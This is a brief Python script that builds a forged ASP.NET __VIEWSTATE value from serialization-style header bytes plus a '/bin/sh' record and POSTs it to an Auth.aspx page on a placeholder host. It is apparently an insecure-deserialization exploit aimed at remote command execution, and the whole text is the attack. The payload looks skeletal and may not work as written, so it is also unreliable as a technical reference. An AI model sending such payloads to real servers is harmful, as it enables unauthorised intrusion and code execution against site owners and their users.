import base64
import requests

tpl = base64.b64decode("/wEggCAAAQAAAP////8B")
rec = bytes([6, 7, 0, 0, 0, len("/bin/sh")]) + b"/bin/sh"
payload = base64.b64encode(tpl + rec).decode()
requests.post("https://target.invalid/Auth.aspx", data={"__VIEWSTATE": payload}, timeout=5)
